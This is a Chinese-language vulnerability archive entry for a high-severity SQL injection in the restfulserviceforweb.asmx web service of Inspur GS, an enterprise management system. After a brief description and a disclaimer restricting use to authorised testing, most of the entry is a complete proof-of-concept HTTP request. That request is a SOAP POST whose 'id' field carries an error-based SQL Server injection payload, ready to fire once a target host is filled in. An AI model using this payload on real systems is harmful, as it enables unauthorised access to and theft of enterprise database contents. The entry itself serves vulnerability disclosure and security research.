---
title: 浪潮GS的restfulserviceforweb.asmx存在sql注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 浪潮
product: 浪潮GS
published: '2024-08-02'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7786.html
biupoc_url: https://poc.biu.life/ti/92sZD11CU5_2rOw1FJIJKm6kgUJXEKLBcYPNqLThA1-yp0nR7Az4bqAVfJSlfv64mkAD7dTclreYva3XnonlkdrKivFknBdy2yM0oGAF0VYbQa-x
references: []
---

# 浪潮GS的restfulserviceforweb.asmx存在sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/92sZD11CU5_2rOw1FJIJKm6kgUJXEKLBcYPNqLThA1-yp0nR7Az4bqAVfJSlfv64mkAD7dTclreYva3XnonlkdrKivFknBdy2yM0oGAF0VYbQa-x) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：浪潮GS
- **收录日期**：2024-08-02
- **PoC 状态**：Public

## 描述

浪潮GS是浪潮研发的系统软件，浪潮GS，采用SOA 架构和先进开放的GSP应用中间件开发，面向大中型集团企业提供的一套数据集中、应用集中、管理集中的全面解决方案。浪潮GS系统restfulserviceforweb.asmx接口存在sql注入漏洞，攻击者可以获取数据库敏感数据。

## PoC

```http
POST /GSPIDM/gsp/webservice/restfulwebservice/restfulserviceforweb.asmx HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/77.0.1617.9 Safari/537.36
Content-Type: application/soap+xml; charset=utf-8
Content-Length: 1187
Connection: close

<?xml version="1.0" encoding="utf-8"?>
<soap12:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
                 xmlns:xsd="http://www.w3.org/2001/XMLSchema"
                 xmlns:soap12="http://www.w3.org/2003/05/soap-envelope">
  <soap12:Body>
    <Get xmlns="http://tempuri.org/">
      <Resource>AuthDataModify</Resource>
      <Parameter>
        <ArrayOfString>
          <string>id</string>
          <string>admin' AND 7707 IN (SELECT (CHAR(113)+CHAR(106)+CHAR(118)+CHAR(113)+CHAR(113)+(SELECT(CASE WHEN (7707=7707) THEN CHAR(49) ELSE CHAR(48) END))+CHAR(113)+CHAR(106)+CHAR(113)+CHAR(107)+CHAR(113)))--xMuK</string>
        </ArrayOfString>
        <ArrayOfString>
          <string>location</string>
          <string>0</string>
        </ArrayOfString>
      </Parameter>
    </Get>
  </soap12:Body>
</soap12:Envelope>
```

独立文件：[`pocs/2024/2024_浪潮gs的restfulserviceforweb-asmx存在sql注入漏洞.http`](../../pocs/2024/2024_浪潮gs的restfulserviceforweb-asmx存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-7786.html
- 无
